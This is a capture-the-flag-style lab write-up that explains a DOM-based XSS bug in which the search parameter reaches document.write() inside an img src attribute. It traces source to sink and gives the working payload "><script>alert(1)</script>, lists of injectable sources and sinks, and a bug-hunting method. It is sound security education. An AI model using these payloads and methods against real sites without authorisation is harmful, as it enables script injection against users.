## Lab Information

- **Type:** DOM-based XSS
    
- **Source:** `location.search`
    
- **Sink:** `document.write()`
    
- **Context:** HTML
    
- **Injection Point:** `search` parameter
    
- **Goal:** Execute `alert(1)`
    

---

# 1. Lab Description

The application contains a **DOM-based Cross-Site Scripting vulnerability** in the search functionality.

The vulnerable JavaScript reads the `search` parameter from the current URL and passes it directly to `document.write()`.

Because the value is controlled by the user and reaches an unsafe HTML sink without sanitization, an attacker can inject HTML/JavaScript into the page.

---

# 2. Identify the Source

The application reads the `search` parameter using:

```javascript
var query = (new URLSearchParams(window.location.search)).get('search');
```

The source is:

```javascript
window.location.search
```

The attacker controls it through the URL:

```text
/?search=USER_INPUT
```

For example:

```text
/?search=alert(1)
```

The important flow is:

```text
URL
 ↓
location.search
 ↓
URLSearchParams
 ↓
query
```

---

# 3. Identify the Sink

The value is passed to:

```javascript
document.write()
```

The vulnerable function is:

```javascript
function trackSearch(query) {
    document.write(
        '<img src="/resources/images/tracker.gif?searchTerms='
        + query +
        '">'
    );
}
```

The dangerous part is:

```javascript
+ query +
```

because `query` is controlled by the user.

Therefore:

```text
User Input
    ↓
query
    ↓
document.write()
```

---

# 4. Source → Sink Analysis

The complete data flow is:

```text
/?search=USER_INPUT
        ↓
window.location.search
        ↓
URLSearchParams(...).get('search')
        ↓
query
        ↓
trackSearch(query)
        ↓
document.write(...)
        ↓
HTML injection
        ↓
XSS
```

This is the core concept of **DOM XSS**.

---

# 5. Why `alert(1)` Alone Doesn't Work

Testing:

```text
/?search=alert(1)
```

only places:

```text
alert(1)
```

inside the `searchTerms` parameter.

The generated HTML is conceptually:

```html
<img src="/resources/images/tracker.gif?searchTerms=alert(1)">
```

The browser interprets:

```text
alert(1)
```

as part of the URL.

It does **not** interpret it as JavaScript code.

Therefore:

```text
alert(1)
```

❌ Not enough.

We need to escape the HTML context first.

---

# 6. Identify the HTML Context

The application generates:

```html
<img src="/resources/images/tracker.gif?searchTerms=USER_INPUT">
```

Our input is therefore inside:

```html
src="USER_INPUT"
```

This is an **HTML attribute context**.

To execute XSS, we need to:

1. Close the existing attribute.
    
2. Close the existing `<img>` element.
    
3. Inject executable HTML/JavaScript.
    

---

# 7. Successful Payload

The successful payload was:

```html
"><script>alert(1)</script>
```

Used as:

```text
/?search="><script>alert(1)</script>
```

---

# 8. How the Payload Works

Original HTML:

```html
<img src="/resources/images/tracker.gif?searchTerms=USER_INPUT">
```

After injecting:

```html
"><script>alert(1)</script>
```

the browser effectively sees:

```html
<img src="/resources/images/tracker.gif?searchTerms=">
<script>alert(1)</script>
```

### First Character

```text
"
```

Closes:

```html
src="..."
```

### Second Character

```text
>
```

Closes the `<img>` tag.

### Then

```html
<script>alert(1)</script>
```

creates a new script element.

The browser executes:

```javascript
alert(1)
```

---

# 9. Why This Is DOM XSS

The important distinction is that the server does not need to insert the malicious payload into the HTML response.

The browser itself executes JavaScript that takes attacker-controlled data and writes it into the DOM.

Therefore:

```text
Server
  ↓
Normal page
  ↓
Browser JavaScript
  ↓
location.search
  ↓
document.write()
  ↓
Injected HTML
  ↓
XSS
```

This is **DOM-based XSS**.

---

# 10. DOM XSS vs Reflected XSS

### Reflected XSS

The server reflects the input into the HTTP response:

```text
Request
 ↓
Server
 ↓
Modified HTML response
 ↓
Browser
 ↓
XSS
```

### DOM XSS

The browser-side JavaScript processes the input:

```text
Request
 ↓
Normal response
 ↓
Browser JavaScript
 ↓
Source
 ↓
Sink
 ↓
XSS
```

This lab demonstrates the second case.

---

# 11. Important Sources

Common DOM XSS sources include:

```javascript
location.search
location.hash
location.href
location.pathname
document.URL
document.referrer
window.name
```

In this lab:

```javascript
location.search
```

is the source.

---

# 12. Important DOM XSS Sinks

Common dangerous sinks include:

```javascript
document.write()
document.writeln()
element.innerHTML
element.outerHTML
insertAdjacentHTML()
eval()
setTimeout()
setInterval()
```

In this lab:

```javascript
document.write()
```

is the sink.

---

# 13. Bug Bounty Methodology

When testing for DOM XSS, don't start by randomly trying payloads.

Use:

### Step 1 — Find Sources

Search JavaScript for:

```text
location.search
location.hash
location.href
document.URL
document.referrer
window.name
```

---

### Step 2 — Trace the Data

Ask:

```text
Can I control this value?
        ↓
Where does it go?
        ↓
Does it reach a dangerous sink?
```

---

### Step 3 — Identify the Sink

Examples:

```javascript
document.write(userInput)
```

or:

```javascript
element.innerHTML = userInput
```

---

### Step 4 — Determine the Context

For example:

```html
<div>INPUT</div>
```

→ HTML context

```html
<input value="INPUT">
```

→ Attribute context

```javascript
var x = 'INPUT';
```

→ JavaScript string context

```html
<script>var x = `INPUT`;</script>
```

→ Template literal context

---

### Step 5 — Build the Payload for the Context

For this lab:

```text
Context:
<img src="INPUT">

Goal:
Break attribute
    ↓
Close tag
    ↓
Inject HTML
```

Payload:

```html
"><script>alert(1)</script>
```

---

# 14. URL Encoding

When putting the payload into a URL, the browser may encode characters.

For example:

```text
"
```

can become:

```text
%22
```

and:

```text
<
```

can become:

```text
%3C
```

This is normal.

`URLSearchParams.get()` decodes the parameter before passing it to:

```javascript
trackSearch(query)
```

Therefore the JavaScript may receive:

```html
"><script>alert(1)</script>
```

even though the URL contains encoded characters.

---

# 15. Key Discovery

The most important discovery in this lab was:

```text
Source:
location.search

        ↓

Processing:
URLSearchParams.get('search')

        ↓

Sink:
document.write()

        ↓

Context:
HTML attribute

        ↓

Payload:
"><script>alert(1)</script>
```

---

# 16. Common Mistakes

### Mistake 1 — Using `alert(1)` directly

```text
?search=alert(1)
```

❌ It's treated as data.

---

### Mistake 2 — Using `<script>` without breaking the attribute

```text
?search=<script>alert(1)</script>
```

Depending on the context, the payload may remain inside:

```html
src="..."
```

and therefore not execute.

---

### Mistake 3 — Ignoring the Sink

Finding:

```javascript
location.search
```

alone does not prove XSS.

You need to trace the data to a dangerous sink.

---

### Mistake 4 — Using a payload without understanding the context

Always identify:

```text
Source → Transformation → Sink → Context
```

before choosing the payload.

---

# 17. Lab Checklist

-  Identify DOM-based XSS
    
-  Identify `location.search` source
    
-  Identify `URLSearchParams`
    
-  Identify `document.write()` sink
    
-  Trace source → sink
    
-  Identify HTML attribute context
    
-  Test simple input
    
-  Understand why `alert(1)` doesn't execute
    
-  Break out of `src`
    
-  Inject HTML
    
-  Execute `alert(1)`
    

---

# 18. Final Payload

```html
"><script>alert(1)</script>
```

Used through:

```text
/?search="><script>alert(1)</script>
```

---

# 19. Key Takeaways

> **DOM XSS happens when attacker-controlled data from a client-side source reaches a dangerous DOM sink without proper sanitization or contextual encoding.**

For this lab:

```text
Source:
location.search

Sink:
document.write()

Context:
<img src="...">

Payload:
"><script>alert(1)</script>
```

The most important habit to develop is:

```text
Find Source
    ↓
Trace Data
    ↓
Find Sink
    ↓
Identify Context
    ↓
Choose Context-Specific Payload
    ↓
Verify Execution
```

This workflow is much more valuable for Bug Bounty than memorizing XSS payloads.